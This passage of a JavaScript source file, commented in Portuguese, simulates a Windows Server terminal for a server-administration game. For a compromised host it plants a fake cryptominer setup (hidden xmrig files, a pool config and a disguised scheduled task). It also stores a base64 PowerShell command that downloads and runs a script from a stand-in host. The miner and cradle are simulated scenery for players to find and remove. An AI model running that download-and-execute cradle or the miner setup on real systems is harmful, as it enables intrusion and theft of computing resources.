/**
 * Terminal simulado: servidores Windows Server 2025 (PowerShell 5.1 + Hyper-V).
 *
 * O motor da linguagem fica em pwsh.js. Aqui ficam o que é do Windows:
 *  - sessão (prompt "PS C:\...>", variáveis, $env:, cmd.exe aninhado)
 *  - sistema de arquivos C:\ montado do estado do jogo (VHDX das VMs, logs do
 *    CBS que enchem o disco, minerador em C:\ProgramData quando o host é invadido)
 *  - cmdlets de arquivos, processos, serviços, tarefas agendadas e sistema
 * Rede, Hyper-V, discos, atualizações, eventos e Defender ficam em winnet.js.
 */
(function () {
  const T = DCT.term;
  const P = T.pwsh;
  const EQ = DCT.data.equipment;
  const HW = DCT.data.hw;
  const { pad, lpad, hash } = T;
  const { obj, def, native, col, VIEWS, toList, fmtValue, getProp, unwrap, truthy, toNum, wildRe, hasWild, isObj } = P;
  const { D, F, L } = T.vfs;
  const vms = () => DCT.sim.vms;
  const SEC = () => DCT.sim.security;
  const lower = (a) => String(a == null ? '' : a).toLowerCase();
  const GB = 1024 * 1024 * 1024, MB = 1024 * 1024;

  const BUILD = '10.0.26100';
  const UBR = (dev) => 2605 + (hash('ubr' + dev.id) % 40);
  const host = (dev) => T.hostName(dev).toUpperCase();
  const HOME = 'C:\\Users\\Administrator';
  const RTM = [2024, 4, 1, 6, 11];

  /** Incidente de invasão aberto neste host (o processo pode já ter sido morto). */
  function compromise(state, dev) {
    return state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id && x.status === 'open') || null;
  }
  const minerAlive = (state, dev) => { const i = compromise(state, dev); return i && i.killed == null ? i : null; };
  const taskAlive = (state, dev) => { const i = compromise(state, dev); return i && !i.cron ? i : null; };
  const MINER_DIR = 'C:\\ProgramData\\EdgeUpdate';
  const TASK = 'MicrosoftEdgeUpdateTaskCore{A1B2C3D4}';
  const POOL = '198.51.100.80';
  const LOADER = '198.51.100.77';
  const ENC = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADcANwAvAGwAZAByAC4AcABzADEAJwApAA==';

  /** Estado mutável do Windows por partida (serviços parados, Defender, recursos). */
  const winStates = new WeakMap();
  function winState(env) {
    let m = winStates.get(env.state);
    if (!m) { m = {}; winStates.set(env.state, m); }
    return m[env.dev.id] || (m[env.dev.id] = { svc: {}, mode: {}, mp: {}, feat: {}, firstSeen: Math.max(0, Math.min(env.dev.bootAt != null ? env.dev.bootAt : env.state.time.hour, env.state.time.hour) - 30) });
  }
  const instHour = (env) => winState(env).firstSeen;

  // =====================================================================
  // Sessão
  // =====================================================================
  function psState(env) {
    const ctx = env.ctx;
    if (!ctx.ps) ctx.ps = { vars: { erroractionpreference: 'Continue', confirmpreference: 'High', maximumhistorycount: 4096, ofs: ' ', progresspreference: 'Continue', warningpreference: 'Continue', verbosepreference: 'SilentlyContinue' }, envSet: {}, errors: [], lastOk: true, lastExit: 0, locs: [], modes: [] };
    if (!ctx.cwd || ctx.cwd === '~') ctx.cwd = ctx.winrm ? HOME + '\\Documents' : HOME;
    return ctx.ps;
  }
  const sessPid = (env) => 6000 + (hash('ps' + env.dev.id + env.state.time.hour) % 3000) * 4;
  function envVars(env) {
    const { state, dev } = env;
    const sp = DCT.sim.hw.specs(dev);
    const cpu = HW.cpus[dev.config.cpu];
    const amd = /AMD/.test(cpu.name);
    const base = {
      ALLUSERSPROFILE: 'C:\\ProgramData', APPDATA: HOME + '\\AppData\\Roaming', CommonProgramFiles: 'C:\\Program Files\\Common Files', 'CommonProgramFiles(x86)': 'C:\\Program Files (x86)\\Common Files', CommonProgramW6432: 'C:\\Program Files\\Common Files',
      COMPUTERNAME: host(dev), ComSpec: 'C:\\Windows\\system32\\cmd.exe', DriverData: 'C:\\Windows\\System32\\Drivers\\DriverData', HOMEDRIVE: 'C:', HOMEPATH: '\\Users\\Administrator', LOCALAPPDATA: HOME + '\\AppData\\Local', LOGONSERVER: '\\\\DC01',
      NUMBER_OF_PROCESSORS: String(sp.vcpu), OS: 'Windows_NT', Path: 'C:\\Windows\\system32;C:\\Windows;C:\\Windows\\System32\\Wbem;C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\;C:\\Windows\\System32\\OpenSSH\\;C:\\Users\\Administrator\\AppData\\Local\\Microsoft\\WindowsApps',
      PATHEXT: '.COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC;.CPL', PROCESSOR_ARCHITECTURE: 'AMD64', PROCESSOR_IDENTIFIER: amd ? 'AMD64 Family 25 Model 17 Stepping 1, AuthenticAMD' : 'Intel64 Family 6 Model 143 Stepping 8, GenuineIntel', PROCESSOR_LEVEL: amd ? '25' : '6', PROCESSOR_REVISION: amd ? '1101' : '8f08',
      ProgramData: 'C:\\ProgramData', ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', ProgramW6432: 'C:\\Program Files', PROMPT: '$P$G', PSModulePath: HOME + '\\Documents\\WindowsPowerShell\\Modules;C:\\Program Files\\WindowsPowerShell\\Modules;C:\\Windows\\system32\\WindowsPowerShell\\v1.0\\Modules',
      PUBLIC: 'C:\\Users\\Public', SSH_CLIENT: T.NOC.ip + ' 51234 22', SSH_CONNECTION: T.NOC.ip + ' 51234 ' + (T.primaryIp(state, dev) || '10.0.1.2') + ' 22', SystemDrive: 'C:', SystemRoot: 'C:\\Windows', TEMP: 'C:\\Users\\ADMINI~1\\AppData\\Local\\Temp', TMP: 'C:\\Users\\ADMINI~1\\AppData\\Local\\Temp',
      USERDNSDOMAIN: 'DC.LOCAL', USERDOMAIN: 'DC', USERDOMAIN_ROAMINGPROFILE: 'DC', USERNAME: 'Administrator', USERPROFILE: HOME, windir: 'C:\\Windows',
    };
    const ps = env.ctx.ps || {};
    for (const k of Object.keys(ps.envSet || {})) {
      const real = Object.keys(base).find((x) => x.toLowerCase() === k.toLowerCase()) || k;
      if (ps.envSet[k] == null) delete base[real]; else base[real] = ps.envSet[k];
    }
    return base;
  }
  function psVersionTable(dev) {
    const h = obj('System.Collections.Hashtable', {}, { __ht: true });
    const ver = '5.1.' + BUILD.split('.')[2] + '.' + UBR(dev);
    h.PSVersion = obj('System.Version', { Major: 5, Minor: 1, Build: 26100, Revision: UBR(dev) }, { __str: ver });
    h.PSEdition = 'Desktop';
    h.PSCompatibleVersions = ['1.0', '2.0', '3.0', '4.0', '5.0', '5.1.' + BUILD.split('.')[2] + '.' + UBR(dev)];
    h.BuildVersion = obj('System.Version', { Major: 10, Minor: 0, Build: 26100, Revision: UBR(dev) }, { __str: BUILD + '.' + UBR(dev) });
    h.CLRVersion = obj('System.Version', { Major: 4, Minor: 0, Build: 30319, Revision: 42000 }, { __str: '4.0.30319.42000' });
    h.WSManStackVersion = obj('System.Version', { Major: 3, Minor: 0, Build: -1, Revision: -1 }, { __str: '3.0' });
    h.PSRemotingProtocolVersion = obj('System.Version', { Major: 2, Minor: 3, Build: -1, Revision: -1 }, { __str: '2.3' });
    h.SerializationVersion = obj('System.Version', { Major: 1, Minor: 1, Build: 0, Revision: 1 }, { __str: '1.1.0.1' });
    return h;
  }
  VIEWS['System.Version'] = { table: [col('Major', 'Major', 'l', 5), col('Minor', 'Minor', 'l', 5), col('Build', 'Build', 'l', 5), col('Revision', 'Revision', 'l', 8)] };

  /** Executor de uma linha (contexto do motor). */
  function mkR(env) {
    const ps = psState(env);
    let fs = null;
    const R = {
      env, ps, display: [], trail: [], under: [], src: '',
      now: () => P.mkDateK(env.now()),
      getFs: () => fs || (fs = winFs(env)),
      envVars: () => envVars(env),
      internet: () => !!(env.snap && env.snap.net.internetUp),
      auto: {
        home: HOME, pid: sessPid(env), pshome: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0', shellid: 'Microsoft.PowerShell', psculture: 'en-US', psuiculture: 'en-US',
        profile: HOME + '\\Documents\\WindowsPowerShell\\Microsoft.PowerShell_profile.ps1', psversiontable: () => psVersionTable(env.dev), nestedpromptlevel: 0, pscommandpath: null,
        host: () => obj('System.Management.Automation.Internal.Host.InternalHost', { Name: 'ServerRemoteHost', Version: '1.0.0.0', InstanceId: T.linux.uuid('host' + env.dev.id), UI: 'System.Management.Automation.Internal.Host.InternalHostUserInterface', CurrentCulture: 'en-US', CurrentUICulture: 'en-US', PrivateData: null, DebuggerEnabled: true, IsRunspacePushed: false, Runspace: 'System.Management.Automation.Runspaces.LocalRunspace' }),
      },
      envStatic: {},
      writeFile: (path, lines, append, c) => writeFile(R, path, lines, append, c),
      readFile: (path, c) => readFile(R, path, c),
      gameHelp: () => gameHelp(R),
      onNotFound: (name) => notFoundHint(R, name),
      staticExtra: (t, m, a) => staticExtra(R, t, m, a),
      httpString: (url) => { const r = T.win.http(env, url); return r.ok ? r.body.join('\n') : ''; },
    };
    const sp = DCT.sim.hw.specs(env.dev);
    Object.assign(R.envStatic, {
      machinename: host(env.dev), username: 'Administrator', userdomainname: 'DC', processorcount: sp.vcpu, is64bitoperatingsystem: true, is64bitprocess: true, newline: '\n', systemdirectory: 'C:\\Windows\\system32', currentdirectory: HOME,
      osversion: obj('System.OperatingSystem', { Platform: 'Win32NT', ServicePack: '', Version: BUILD + '.0', VersionString: 'Microsoft Windows NT ' + BUILD + '.0' }, { __str: 'Microsoft Windows NT ' + BUILD + '.0' }),
      tickcount: Math.max(1, env.state.time.hour - (env.dev.bootAt || 0)) * 3600000 + (env.session.secs || 0) * 1000, version: obj('System.Version', { Major: 4, Minor: 0, Build: 30319, Revision: 42000 }, { __str: '4.0.30319.42000' }),
    });
    return R;
  }
  function staticExtra(R, t, m, a) {
    const env = R.env;
    if (t === 'environment') {
      if (m === 'getenvironmentvariable') { const e = envVars(env); const k = Object.keys(e).find((x) => lower(x) === lower(fmtValue(a[0]))); return k ? e[k] : null; }
      if (m === 'setenvironmentvariable') { R.ps.envSet[fmtValue(a[0])] = a[1] == null ? null : fmtValue(a[1]); return null; }
      if (m === 'getlogicaldrives') return ['C:\\'];
      if (m === 'exit') throw { exit: true, code: toNum(a[0]) };
    }
    if (t === 'net.dns') {
      if (m === 'gethostname') return T.hostName(env.dev);
      if (m === 'gethostaddresses' || m === 'gethostentry' || m === 'resolve') { const r = T.win.dnsLookup(env, fmtValue(a[0])); if (!r) throw P.rtErr('Exception calling "' + m + '" with "1" argument(s): "No such host is known"', 'NotSpecified: (:) [], MethodInvocationException', 'SocketException'); return [obj('System.Net.IPAddress', { Address: 0, AddressFamily: 'InterNetwork', IPAddressToString: r.ip }, { __str: r.ip })]; }
    }
    if (t === 'io.file') {
      const fs = R.getFs();
      const n = fs.stat(fs.abs(env.ctx.cwd, fmtValue(a[0])));
      if (m === 'exists') return !!n && n.t !== 'd';
      if (m === 'readalllines' || m === 'readalltext') { if (!n) throw P.rtErr('Exception calling "' + m + '" with "1" argument(s): "Could not find file \'' + fs.abs(env.ctx.cwd, fmtValue(a[0])) + '\'."', 'NotSpecified: (:) [], MethodInvocationException', 'FileNotFoundException'); const l = fs.read(n).map((x) => (typeof x === 'string' ? x : x.t)); return m === 'readalltext' ? l.join('\r\n') : l; }
      if (m === 'writealltext' || m === 'writealllines' || m === 'appendalltext') { writeFile(R, fmtValue(a[0]), toList(a[1]).map(fmtValue).join('\n').split('\n'), m === 'appendalltext'); return null; }
    }
    return undefined;
  }

  // =====================================================================
  // Sistema de arquivos C:\
  // =====================================================================
  const evtx = (name, mb) => [name + '.evtx', F(null, { size: Math.round(mb * MB), bin: 'ElfFile', attr: 'a', protect: 'log aberto pelo serviço Windows Event Log (use Clear-EventLog ou wevtutil cl)' })];
  const exe = (kb, o) => F(null, Object.assign({ size: Math.round(kb * 1024), bin: 'MZ', mtime: RTM }, o));
  const vmGuid = (c) => T.linux.uuid('vm' + c.id).toUpperCase();
  function winTree(env) {
    const { state, dev } = env;
    const sp = DCT.sim.hw.specs(dev);
    const inst = instHour(env);
    const u = T.linux.diskUsage(state, dev);
    const mn = compromise(state, dev);
    const list = vms().ofHost(state, dev.id);
    const hourNow = state.time.hour;
    const ws = winState(env);
    const free = () => { DCT.sim.incidents.freeDisk(state, dev.id); dev._vacuumed = state.time.hour; };
    const cabs = Math.max(3, Math.min(9, Math.round(u.journal * 2)));
    const cbsKids = { 'CBS.log': F(() => cbsLog(env), { size: Math.round(u.journal * 0.18 * GB), mtime: hourNow, protect: 'CBS.log está aberto pelo serviço TrustedInstaller (Windows Modules Installer)' }) };
    for (let i = 0; i < cabs; i++) {
      const k = T.clock(Math.max(0, hourNow - (cabs - i) * 26), (hash('cab' + i) % 3600));
      cbsKids['CbsPersist_' + k.Y + T.z2(k.M) + T.z2(k.D) + T.z2(k.hh) + T.z2(k.mm) + T.z2(k.ss) + '.cab'] = F(null, { size: Math.round((u.journal * 0.82 / cabs) * GB), bin: 'MSCF', mtime: Math.max(0, hourNow - (cabs - i) * 26), onRemove: free });
    }
    const vmcx = {};
    const vhdx = {};
    for (const c of list) {
      const st = vms().state(state, c);
      const inUse = st !== 'shut off' ? 'o arquivo está em uso pelo processo vmwp.exe da VM ' + vms().name(state, c) : null;
      const g = vmGuid(c);
      vmcx[g + '.vmcx'] = F(null, { size: 81920, bin: 'vmcx', mtime: c.startedAt || inst, protect: inUse || 'configuração da VM: use Remove-VM (o NOC não remove VMs de cliente)' });
      vmcx[g + '.vmgs'] = F(null, { size: 4194304, bin: 'vmgs', mtime: c.startedAt || inst, protect: inUse || 'estado de convidado da VM' });
      if (st !== 'shut off') vmcx[g + '.VMRS'] = F(null, { size: 49152, bin: 'vmrs', mtime: hourNow, protect: inUse });
      vhdx[vms().name(state, c) + '.vhdx'] = F(null, { size: Math.round(c.req.storageGB * 0.62 * GB), bin: 'vhdxfile', mtime: hourNow, protect: (inUse || 'disco da VM do cliente') + ' — apagar um VHDX destrói os dados do cliente' });
    }
    const sys32 = {
      'cmd.exe': exe(339), 'notepad.exe': exe(351), 'PING.EXE': exe(22), 'ipconfig.exe': exe(36), 'NETSTAT.EXE': exe(44), 'tasklist.exe': exe(96), 'taskkill.exe': exe(90), 'schtasks.exe': exe(232), 'Dism.exe': exe(290), 'systeminfo.exe': exe(98), 'whoami.exe': exe(80), 'HOSTNAME.EXE': exe(16), 'TRACERT.EXE': exe(20), 'nslookup.exe': exe(104), 'ARP.EXE': exe(36), 'ROUTE.EXE': exe(28), 'shutdown.exe': exe(32), 'sc.exe': exe(84), 'net.exe': exe(64), 'findstr.exe': exe(36), 'find.exe': exe(20), 'where.exe': exe(52), 'icacls.exe': exe(44), 'wevtutil.exe': exe(288),
      'vmms.exe': exe(9152), 'vmwp.exe': exe(3412), 'vmcompute.exe': exe(2420), 'lsass.exe': exe(84), 'csrss.exe': exe(20), 'svchost.exe': exe(80), 'services.exe': exe(728), 'winlogon.exe': exe(900), 'wininit.exe': exe(468), 'smss.exe': exe(168), 'conhost.exe': exe(1048), 'ntoskrnl.exe': exe(12440), 'kernel32.dll': exe(812), 'ntdll.dll': exe(2484), 'user32.dll': exe(1844), 'msvcrt.dll': exe(636), 'sconfig.cmd': F(['@echo off', 'PowerShell -NoProfile -Command "Invoke-SConfig"'], { mtime: RTM }),
      drivers: D({
        etc: D({ hosts: F(() => hostsFile(env), { mtime: inst }), networks: F(['# Copyright (c) 1993-1999 Microsoft Corp.', '', 'loopback                 127', 'campus                   284', 'london                   2227'], { mtime: RTM }), protocol: F(['# Copyright (c) 1993-2006 Microsoft Corp.', '', 'ip       0     IP         # Internet protocol', 'icmp     1     ICMP       # Internet control message protocol', 'tcp      6     TCP        # Transmission control protocol', 'udp      17    UDP        # User datagram protocol'], { mtime: RTM }), services: F(['# Copyright (c) 1993-2004 Microsoft Corp.', '', 'echo                7/tcp', 'ftp                21/tcp                           #FTP, control', 'ssh                22/tcp                           #SSH Remote Login Protocol', 'http               80/tcp    www www-http           #World Wide Web', 'https             443/tcp    MCom                   #HTTP over TLS/SSL', 'microsoft-ds      445/tcp', 'ms-wbt-server    3389/tcp                           #Microsoft Terminal Server', 'wsman            5985/tcp                           #WS-Management'], { mtime: RTM }) }, { mtime: RTM }),
        'ndis.sys': exe(1592), 'tcpip.sys': exe(3340), 'storport.sys': exe(824), 'vmswitch.sys': exe(3120), 'winhv.sys': exe(424), 'percsas3i.sys': exe(512, { mtime: inst }), 'i40ea68.sys': exe(780, { mtime: inst }),
      }, { mtime: RTM }),
      config: D({ SAM: F(null, { size: 65536, bin: 'regf', attr: 'a', protect: 'hive do registro carregado pelo sistema' }), SECURITY: F(null, { size: 65536, bin: 'regf', protect: 'hive do registro carregado pelo sistema' }), SOFTWARE: F(null, { size: 96 * MB, bin: 'regf', protect: 'hive do registro carregado pelo sistema' }), SYSTEM: F(null, { size: 24 * MB, bin: 'regf', protect: 'hive do registro carregado pelo sistema' }) }, { mtime: hourNow, denyList: false }),
      winevt: D({ Logs: D(Object.fromEntries([evtx('Application', 20), evtx('System', 20), evtx('Security', 20), evtx('Setup', 1.07), evtx('Windows PowerShell', 15), evtx('Microsoft-Windows-Hyper-V-Worker-Admin', 1.07), evtx('Microsoft-Windows-Hyper-V-VMMS-Admin', 1.07), evtx('Microsoft-Windows-Windows Defender%4Operational', 1.07), evtx('OpenSSH%4Operational', 1.07), evtx('Microsoft-Windows-TaskScheduler%4Operational', 10)]), { mtime: hourNow }) }, { mtime: RTM }),
      OpenSSH: D({ 'ssh.exe': exe(1224), 'sshd.exe': exe(1340), 'ssh-keygen.exe': exe(460), 'ssh-agent.exe': exe(392), 'scp.exe': exe(348), 'sftp.exe': exe(372) }, { mtime: RTM }),
      WindowsPowerShell: D({ 'v1.0': D({ 'powershell.exe': exe(452), 'powershell_ise.exe': exe(232), Modules: D({ Hyper_V: D({}), Defender: D({}), NetTCPIP: D({}), ScheduledTasks: D({}), Storage: D({}), DISM: D({}) }, { mtime: RTM }) }, { mtime: RTM }) }, { mtime: RTM }),
      Tasks: D(Object.assign({ Microsoft: D({ Windows: D({}, { mtime: RTM }) }, { mtime: RTM }) }, taskAlive(state, dev) ? { [TASK]: F(() => taskXml(env), { mtime: mn.openedAt, onRemove: () => SEC().removeCron(state, dev.id) }) } : {}), { mtime: mn ? mn.openedAt : inst }),
      LogFiles: D({ Firewall: D({ 'pfirewall.log': F(['#Version: 1.5', '#Software: Microsoft Windows Firewall', '#Time Format: Local', '#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid'], { mtime: hourNow }) }) }, { mtime: inst }),
    };
    const sxsDirs = {};
    for (const n of ['amd64_microsoft-windows-hyper-v-vmms_31bf3856ad364e35_10.0.26100.' + UBR(dev) + '_none_8d9b2c1f0e3a4b77', 'amd64_microsoft-windows-openssh-server_31bf3856ad364e35_10.0.26100.1_none_2c4e8f1b7a9d3e10', 'amd64_microsoft-windows-tcpip_31bf3856ad364e35_10.0.26100.' + UBR(dev) + '_none_5f0a9b2e7c1d4e3a', 'Backup', 'Catalogs', 'Manifests', 'Temp']) sxsDirs[n] = D({}, { mtime: RTM });
    const winKids = {
      System32: D(sys32, { mtime: hourNow, noRecurse: true }),
      SysWOW64: D({ 'cmd.exe': exe(281), 'ntdll.dll': exe(1676) }, { mtime: RTM, noRecurse: true }),
      Logs: D({ CBS: D(cbsKids, { mtime: hourNow }), DISM: D({ 'dism.log': F(() => dismLog(env), { mtime: dev._vacuumed || inst }) }, { mtime: inst }), WindowsUpdate: D({}, { mtime: hourNow }), NetSetup: D({}, { mtime: inst }) }, { mtime: hourNow }),
      SoftwareDistribution: D({ Download: D({}, { mtime: hourNow }), DataStore: D({ 'DataStore.edb': F(null, { size: 48 * MB, bin: 'edb', protect: 'banco de dados do Windows Update em uso (serviço wuauserv)' }) }, { mtime: hourNow }) }, { mtime: inst }),
      WinSxS: D(sxsDirs, { mtime: hourNow, noRecurse: true, du: 9.6 * GB, protect: 'o repositório de componentes pertence ao TrustedInstaller: limpe com Dism /Online /Cleanup-Image /StartComponentCleanup', denied: 'files' }),
      Temp: D({}, { mtime: hourNow }),
      Panther: D({ 'setupact.log': F(['2024-04-01 06:11:03, Info                  [0x0601da] IBS    Setup has started phase 4'], { mtime: inst }) }, { mtime: inst }),
      'explorer.exe': exe(5212), 'notepad.exe': exe(351), 'regedit.exe': exe(358), 'win.ini': F(['; for 16-bit app support', '[fonts]', '[extensions]', '[mci extensions]', '[files]', '[Mail]', 'MAPI=1'], { mtime: RTM }), 'system.ini': F(['; for 16-bit app support', '[386Enh]', 'woafont=dosapp.fon', 'EGA80WOA.FON=EGA80WOA.FON', '[drivers]', 'wave=mmdrv.dll', 'timer=timer.drv'], { mtime: RTM }), 'WindowsUpdate.log': F(['Windows Update logs are now generated using ETW (Event Tracing for Windows).', 'Please run the Get-WindowsUpdateLog PowerShell command to convert ETW traces into a readable WindowsUpdate.log.', '', 'For more information, please visit https://go.microsoft.com/fwlink/?LinkId=518345'], { mtime: RTM }),
    };
    const progData = {
      Microsoft: D({
        Windows: D({
          'Hyper-V': D({ 'Virtual Machines': D(vmcx, { mtime: hourNow }), 'Snapshots': D({}, { mtime: inst }), 'data.vmcx': F(null, { size: 20480, bin: 'vmcx', mtime: hourNow, protect: 'catálogo do Hyper-V em uso pelo vmms' }) }, { mtime: inst }),
          'Virtual Hard Disks': D(vhdx, { mtime: hourNow }),
        }, { mtime: inst }),
        'Windows Defender': D({ Platform: D({ ['4.18.' + (25090 + hash('mp') % 50) + '.3000-0']: D({ 'MsMpEng.exe': exe(132), 'MpCmdRun.exe': exe(1600) }, { mtime: inst }) }, { mtime: inst }), Scans: D({ History: D({}, { mtime: hourNow }) }, { mtime: hourNow }) }, { mtime: inst }),
      }, { mtime: inst }),
      ssh: D({
        sshd_config: F(['# This is the sshd server system-wide configuration file.  See', '# sshd_config(5) for more information.', '', '#Port 22', '#AddressFamily any', '#ListenAddress 0.0.0.0', '', '#PermitRootLogin prohibit-password', '#StrictModes yes', '#MaxAuthTries 6', '', 'AuthorizedKeysFile\t.ssh/authorized_keys', '', 'PasswordAuthentication ' + (mn ? 'yes' : 'no'), '#PermitEmptyPasswords no', '', '# override default of no subsystems', 'Subsystem\tsftp\tsftp-server.exe', '', 'Match Group administrators', '       AuthorizedKeysFile __PROGRAMDATA__/ssh/administrators_authorized_keys'], { mtime: mn ? mn.openedAt - 1 : inst }),
        administrators_authorized_keys: F(['ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI' + T.code('noc' + dev.id, 43) + ' noc@' + T.NOC.name], { mtime: inst }),
        'ssh_host_ed25519_key': F(null, { size: 444, bin: 'key', mtime: inst, protect: 'chave privada do host SSH' }), 'ssh_host_ed25519_key.pub': F(['ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI' + T.code('hk' + dev.id, 43) + ' system@' + host(dev)], { mtime: inst }),
        logs: D({ 'sshd.log': F(() => sshdLog(env), { mtime: hourNow }) }, { mtime: inst }),
      }, { mtime: inst }),
      'Package Cache': D({}, { mtime: inst }),
    };
    if (mn) {
      progData.EdgeUpdate = D(Object.assign({
        'config.json': F(['{', '    "autosave": true,', '    "background": true,', '    "cpu": { "enabled": true, "huge-pages": true, "max-threads-hint": 100 },', '    "donate-level": 1,', '    "pools": [', '        {', '            "url": "' + POOL + ':3333",', '            "user": "4' + T.code('wallet' + dev.id, 94) + '",', '            "pass": "' + T.hostName(dev) + '",', '            "tls": true,', '            "keepalive": true', '        }', '    ]', '}'], { mtime: mn.openedAt, attr: 'h' }),
      }, mn.killed == null ? { 'xmrig.exe': exe(6380, { mtime: mn.openedAt, attr: 'h', protect: 'xmrig.exe está em execução: encerre o processo antes (Stop-Process -Name xmrig -Force)' }), 'WinRing0x64.sys': exe(14, { mtime: mn.openedAt, attr: 'h', protect: 'driver carregado pelo xmrig' }) } : { 'xmrig.exe': exe(6380, { mtime: mn.openedAt, attr: 'h' }), 'WinRing0x64.sys': exe(14, { mtime: mn.openedAt, attr: 'h' }) }), { mtime: mn.openedAt, attr: 'h' });
    }
    const userDir = (extra) => D(Object.assign({
      Desktop: D({}, { attr: 'r', mtime: inst }), Documents: D({ WindowsPowerShell: D({}, { mtime: inst }) }, { attr: 'r', mtime: inst }), Downloads: D({}, { attr: 'r', mtime: inst }), Favorites: D({}, { attr: 'r', mtime: inst }), Links: D({}, { attr: 'r', mtime: inst }), Music: D({}, { attr: 'r', mtime: inst }), Pictures: D({}, { attr: 'r', mtime: inst }), 'Saved Games': D({}, { attr: 'r', mtime: inst }), Searches: D({}, { attr: 'r', mtime: inst }), Videos: D({}, { attr: 'r', mtime: inst }), Contacts: D({}, { attr: 'r', mtime: inst }),
    }, extra), { mtime: inst });
    const admin = userDir({
      '.ssh': D({ known_hosts: F(() => list.length ? [] : [], { mtime: inst }) }, { mtime: inst }),
      AppData: D({ Local: D({ Temp: D({}, { mtime: hourNow }), Microsoft: D({ Windows: D({}, { mtime: inst }) }, { mtime: inst }) }, { mtime: hourNow }), LocalLow: D({}, { mtime: inst }), Roaming: D({ Microsoft: D({ Windows: D({ PowerShell: D({ PSReadLine: D({ 'ConsoleHost_history.txt': F(() => env.session.history.slice(), { mtime: hourNow }) }, { mtime: hourNow }) }, { mtime: inst }) }, { mtime: inst }) }, { mtime: inst }) }, { mtime: inst }) }, { attr: 'h', mtime: inst }),
      'NTUSER.DAT': F(null, { size: 1310720, bin: 'regf', attr: 'ah', mtime: hourNow, protect: 'perfil do usuário carregado (HKCU)' }),
      'ntuser.dat.LOG1': F(null, { size: 917504, bin: 'regf', attr: 'ahs', mtime: hourNow, protect: 'log do registro em uso' }),
      'ntuser.ini': F(['[General]'], { attr: 'hs', mtime: inst }),
    });
    void ws;
    const vendor = EQ[dev.model].vendor;
    return D({
      '$Recycle.Bin': D({ ['S-1-5-21-' + (hash('sid' + dev.id) % 900000000 + 1000000000) + '-500']: D({}, { attr: 'hs', mtime: inst }) }, { attr: 'hs', mtime: inst }),
      'Documents and Settings': L('C:\\Users', { attr: 'hs', mtime: RTM }),
      PerfLogs: D({}, { mtime: RTM }),
      'Program Files': D({
        'Common Files': D({}, { mtime: inst }), 'Hyper-V': D({ 'vmconnect.exe': exe(1612) }, { mtime: RTM }), 'Internet Explorer': D({}, { mtime: RTM }), ModifiableWindowsApps: D({}, { mtime: RTM }),
        'Windows Defender': D({ 'MpCmdRun.exe': exe(1600), 'MsMpEng.exe': exe(132) }, { mtime: inst }), 'Windows Defender Advanced Threat Protection': D({}, { mtime: RTM }),
        WindowsPowerShell: D({ Modules: D({ PSWindowsUpdate: D({ '2.2.1.5': D({ 'PSWindowsUpdate.psd1': F(['@{', "    ModuleVersion = '2.2.1.5'", "    Author = 'Michal Gajda'", '}'], { mtime: inst }) }, { mtime: inst }) }, { mtime: inst }), PackageManagement: D({}, { mtime: RTM }), PowerShellGet: D({}, { mtime: RTM }) }, { mtime: inst }) }, { mtime: inst }),
        [vendor === 'Dell' ? 'Dell' : 'Broadcom']: D(vendor === 'Dell' ? { SysMgt: D({ iDRACTools: D({ racadm: D({ 'racadm.exe': exe(4410) }) }) }, { mtime: inst }), PERCCLI: D({ 'perccli64.exe': exe(7820) }, { mtime: inst }) } : { StorCLI: D({ 'storcli64.exe': exe(7720) }, { mtime: inst }) }, { mtime: inst }),
      }, { attr: 'r', mtime: inst }),
      'Program Files (x86)': D({ 'Common Files': D({}, { mtime: RTM }), 'Internet Explorer': D({}, { mtime: RTM }), Microsoft: D({}, { mtime: RTM }), 'Windows Defender': D({}, { mtime: RTM }), WindowsPowerShell: D({}, { mtime: RTM }) }, { attr: 'r', mtime: RTM }),
      ProgramData: D(progData, { attr: 'h', mtime: hourNow }),
      'System Volume Information': D({}, { attr: 'hs', mtime: inst, denied: true }),
      Users: D({
        Administrator: admin,
        'All Users': L('C:\\ProgramData', { attr: 'hs', mtime: RTM }),
        Default: userDir({}),
        'Default User': L('C:\\Users\\Default', { attr: 'hs', mtime: RTM }),
        Public: D({ Documents: D({}, { attr: 'r', mtime: RTM }), Downloads: D({}, { attr: 'r', mtime: RTM }), Music: D({}, { attr: 'r', mtime: RTM }), Pictures: D({}, { attr: 'r', mtime: RTM }), Videos: D({}, { attr: 'r', mtime: RTM }), Desktop: D({}, { attr: 'rh', mtime: RTM }), Libraries: D({}, { attr: 'rhs', mtime: RTM }), 'desktop.ini': F(['[.ShellClassInfo]', 'LocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21816'], { attr: 'hs', mtime: RTM }) }, { attr: 'r', mtime: RTM }),
        'desktop.ini': F(['[.ShellClassInfo]', 'LocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21813'], { attr: 'hs', mtime: RTM }),
      }, { attr: 'r', mtime: inst }),
      Windows: D(winKids, { mtime: hourNow }),
      'pagefile.sys': F(null, { size: Math.round(Math.min(32, sp.ramGB * 0.05) * GB), bin: 'page', attr: 'ahs', mtime: env.dev.bootAt || inst, protect: 'arquivo de paginação em uso pelo Windows' }),
      'DumpStack.log.tmp': F(null, { size: 12288, bin: 'dump', attr: 'ahs', mtime: env.dev.bootAt || inst, protect: 'em uso pelo kernel' }),
    }, { mtime: hourNow });
  }
  function hostsFile(env) {
